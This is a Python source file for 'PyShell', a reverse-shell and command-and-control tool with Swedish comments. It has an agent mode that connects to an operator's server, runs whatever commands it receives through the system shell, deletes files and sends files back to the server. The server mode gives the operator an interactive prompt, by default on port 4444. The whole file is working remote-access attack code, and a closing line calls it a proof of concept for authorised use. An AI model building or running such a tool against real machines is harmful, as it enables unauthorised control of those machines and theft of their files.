# PyShell_server
import socket
import concurrent.futures 
import argparse
import shlex
import os
import subprocess
import threading
import sys

# ===============================
# Agent class: Ansluter till server, tar emot och exekverar kommandon
# ===============================
class Agent():
    def __init__(self, ip, port):
        # Skapa TCP socket och anslut till C2 server
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.connect((ip, port))
        # Instansiera kommando hanterare för lokal exekvering
        self.shell = Agent.Shell(self.socket)

    def start(self):
        # Main loop: Ta emot kommandon, exekvera och skicka resultat
        while True:
            cmd = self.socket.recv(1024)              # ta emot kommando
            if cmd == b'':
                self.socket.send('NOP')
            output = self.shell.execute(cmd.decode())  # Exekvera kommando och spara resultat
            self.socket.send(output)                   # Skicka resultat till C2

    # ===============================
    # Inner Shell class: Hanterar lokal exekvering
    # ===============================
    class Shell():
        def __init__(self, agent_socket):
            self.cwd = os.getcwd()          # Spåra current working directory
            self.socket = agent_socket

        def execute(self, command):
            try:
                command = shlex.split(command)  # Separera kommando-sträng

                # Dict med special kommandon
                spec_cmd = {
                    'cd': self.cd,
                    'pwd': self.pwd,
                    'ls': self.ls,
                    'exit': quit,
                    'del': self.delete
                }

                # Om kommandot finns i dictionary, exekvera den funktionen
                if command[0] in spec_cmd:
                    return spec_cmd[command[0]](command)
                
                # Filöverföring kräver särskild behandling
                if command[0] == 'getfile':
                    self.getfile(command)
                    return 'Done'.encode()
                if command[0] == 'putfile':
                    self.putfile(command)
                    return 'Done'.encode()
                

                # Annars exekvera somm systemkommando
                output = subprocess.check_output(command, shell=True, cwd=self.cwd)
                if output:
                    return output
                else:
                    return 'Done'.encode()
            
            except Exception as e:
                # Returnera felkoder som bytes så de skickas till C2
                return str(e).encode()

        # Ändra dir
        def cd(self, command):
            if len(command) < 2:
                return b"cd: missing operand"
            target_dir = command[1]
            try:
                self.cwd = os.path.abspath(os.path.join(self.cwd, target_dir))
                os.chdir(self.cwd)
                return self.cwd.encode()
            except Exception as e:
                return str(e).encode()

        # Skriv ut cwd
        def pwd(self, *_):
            return self.cwd.encode()
        
        # ls / dir, skriv ut innehåll (windows style)
        def ls(self, *_):
            cmd = 'chcp 65001 >nul & dir'  # tvinga UTF-8 output
            output = subprocess.check_output(cmd, shell=True, cwd=self.cwd,
                                     text=True, encoding='utf-8', errors='replace')
            return output.encode()
        
        # Radera filer (del är ej fil på windows)
        def delete(self, command):
            if len(command) < 2:
                return b"del: missing operand"
            try:
                os.remove(command[1])
                return f"{command[1]} deleted.".encode()
            except Exception as e:
                return str(e).encode()
        
        # generator för att göra en fil till en "iterable"
        def file_chunks(self, filename: str, buffer_size: int = 4096):
            with open(filename, "rb") as f:
                while True:
                    chunk = f.read(buffer_size)
                    if not chunk:
                        break
                    yield chunk

        # Filöverföring
        def getfile(self, command):
            filename = command[1]
            try:
                for chunk in self.file_chunks(filename):
                    self.socket.sendall(chunk)
                self.socket.sendall(b"<END>")
            except FileNotFoundError:
                self.socket.sendall(b"ERROR: file not found<END>")

        def putfile(self, command):
            filename = command[1]
            with open('tempfile', 'wb') as f:
                while True:
                    chunk = self.socket.recv(1024)
                    if b"<END>" in chunk:
                        f.write(chunk.replace(b"<END>", b""))
                        break
                    if b"ERROR: file not found<END>" in chunk:
                        os.remove(f)
                        break
                    f.write(chunk)
            os.rename('tempfile', filename)
            print(f'File saved as {filename}')



# ===============================
# Server class: Lyssna efter anslutning och hantera session
# ===============================
class Server:
    def __init__(self, ip, port):
        # Skapa TCP socket och lyssna efter anslutningar
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.bind((ip, port))
        self.server.listen(1)
        self.running = True # Används för att avsluta programmet
        print(f"[*] Listening on {ip}:{port}")
    
    def start(self):
        # Acceptera anslutningar
        while self.running:
            client_socket, client_adress = self.server.accept()
            client_adress = f"{client_adress[0]}:{client_adress[1]}"
            print(f"[*] Accepted connection from {client_adress}")
            self.handle_socket(client_socket, client_adress)

    # Hantera session
    def handle_socket(self, client_socket, client_adress):
        try:
            print(f'[*] Initialized connection with agent at {client_adress}')
            while True: # loop för att skicka kommandon och skriva ut reslutat
                req = input('PyS> ')  # Command prompt
                if req == '':
                    continue
                if req == "exit":
                    exit = self.exit(client_socket)
                    if exit:
                        print('Shutting down')
                        self.running = False
                        break
                
                # Särskild hantering för filöverföring
                if req == 'getfile':
                    filename = input("Enter filename: ")
                    if filename == 'back':
                        continue
                    client_socket.send(f'getfile {filename}'.encode())
                    with open('tempfile', 'wb') as f:
                        while True:
                            chunk = client_socket.recv(1024)
                            if b"<END>" in chunk:
                                f.write(chunk.replace(b"<END>", b""))
                                break
                            if b"ERROR: file not found<END>" in chunk:
                                print(b"ERROR: file not found")
                                os.remove(f)
                                break
                            f.write(chunk)
                    os.rename('tempfile', filename)
                    print(f'File saved as {filename}')
                    continue

                if req == 'putfile':
                    dir_contents = os.listdir()
                    files = '\n'.join(dir_contents)
                    
                    print(files)
                    filename = input('Enter filename: ')
                    if filename == 'back':
                        continue
                    client_socket.send(f'putfile {filename}'.encode())
                    self.putfile(client_socket, filename)
                    continue

                # Skicka kommando
                client_socket.send(req.encode())

                # Ta emot svar
                data = b""
                while True:
                    chunk = client_socket.recv(1024)
                    if not chunk:
                        break
                    data += chunk
                    
                    # stoppa när mindre än buffer_size, troligen slut
                    if len(chunk) < 1024:
                        break

                print(data.decode('utf-8', errors='replace'))

        except Exception as e:
            print(f"[*] {e}", flush=True)


    # generator för att göra en fil till en "iterable" (skamlöst kopierat från agentklassen)
    def file_chunks(self, filename: str, buffer_size: int = 4096):
        with open(filename, "rb") as f:
            while True:
                chunk = f.read(buffer_size)
                if not chunk:
                    break
                yield chunk

    # Filöverföring
    def putfile(self, client_socket, filename):
        try:
            for chunk in self.file_chunks(filename):
                client_socket.sendall(chunk)
            client_socket.sendall(b"<END>")
            print("File sent:", filename)
        except FileNotFoundError:
            self.socket.sendall(b"ERROR: file not found<END>")
        
    # Bekräfta, stäng sockets
    def exit(self, client_socket):
        print("[*] Exiting will terminate all active connections. Are you sure you want to exit?")
        sure = input('Y/N: ')
        if sure.lower() == 'y':
            client_socket.close()
            self.server.close()
            return True
        else:
            return False

# ===============================
# Entrypoints för argparse
# ===============================
def server(args):
    server = Server(args.bind, args.port)
    server.start()

def agent(args):
    agent = Agent(args.remote, args.port)
    agent.start()


# ===============================
# CLI setup för argparse
# ===============================
parser = argparse.ArgumentParser(
    prog='PyShell',
    description='Server and agent for remote shell access',
    epilog='This program is meant to be used as a proof of concept and should never be used on systems without explicit permission from its owner.'
)
sub_parser = parser.add_subparsers(dest='mode', required=True)

# Server mode alternativ
prs_serv = sub_parser.add_parser('server')
prs_serv.add_argument('-b', '--bind', help='Local address to bind to', default='0.0.0.0')
prs_serv.add_argument('-p', '--port', help='Local port to bind to', default=4444, type=int)
prs_serv.set_defaults(func=server)

# Agent mode alternativ
prs_agent = sub_parser.add_parser('agent')
prs_agent.add_argument('-r', '--remote', help='Remote IP to connect to')
prs_agent.add_argument('-p', '--port', help='Remote port to connect to', type=int)
prs_agent.set_defaults(func=agent)

# Parse:a argument och starta relaterad funktion
args = parser.parse_args()
args.func(args)
